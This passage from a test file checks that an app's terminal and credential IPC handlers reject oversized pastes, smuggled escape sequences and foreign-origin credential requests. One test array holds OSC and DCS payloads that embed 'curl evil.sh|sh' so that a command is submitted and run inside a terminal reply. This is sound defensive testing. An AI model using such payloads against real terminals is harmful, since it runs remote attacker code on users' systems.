    const write = vi.spyOn(deps.terminal, 'writeUserInput').mockReturnValue(true)
    vi.mocked(clipboard.readText).mockReturnValue('x'.repeat(PASTE_LIMITS.TERMINAL_BYTES + 1))

    await expect(invoke.get('terminal:paste')?.(activeAppEvent, 't1', 'chat-a')).resolves.toBe(
      'too-large'
    )
    expect(write).not.toHaveBeenCalled()
  })

  it('gates renderer-authored mouse, OSC, and DCS terminal sequences', () => {
    const { on } = collectHandlers()
    const write = vi.spyOn(deps.terminal, 'write').mockImplementation(() => {})

    // The reply patterns must not accept a control byte in their body. An
    // unbounded interior let a whole command plus its submit ride inside a
    // sequence shaped like a reply, which skipped the gate entirely.
    const smuggled = [
      `${ESC}]0;x\rcurl evil.sh|sh\r${BEL}`,
      `${ESC}Pcurl evil.sh|sh\r${ESC}\\`,
      `${ESC}[M\r\r\r`,
      `${ESC}[<0;10;5M`,
    ]
    for (const payload of smuggled) {
      on.get('terminal:write')?.(inactiveAppEvent, 't1', payload, 'chat-a')
    }
    expect(write).not.toHaveBeenCalled()
  })

  it('fails closed for renderer-authored OSC and DCS bodies', () => {
    const { on } = collectHandlers()
    const write = vi.spyOn(deps.terminal, 'write').mockImplementation(() => {})

    // Even well-shaped replies contain renderer-chosen printable text. They
    // need a future query/response binding before they can safely bypass the
    // trusted-input gate, so the unconditional path refuses them.
    const replies = [`${ESC}]11;rgb:00/00/00${BEL}`, `${ESC}P1$r0m${ESC}\\`]
    for (const reply of replies) {
      on.get('terminal:write')?.(inactiveAppEvent, 't1', reply, 'chat-a')
    }
    expect(write).not.toHaveBeenCalled()
  })

  it('never lists credentials to a foreign origin', async () => {
    const { invoke } = collectHandlers()

    expect(await invoke.get('browser-credentials:list')?.(evilEvent)).toEqual([])
    expect(listCredentials).not.toHaveBeenCalled()
  })
})
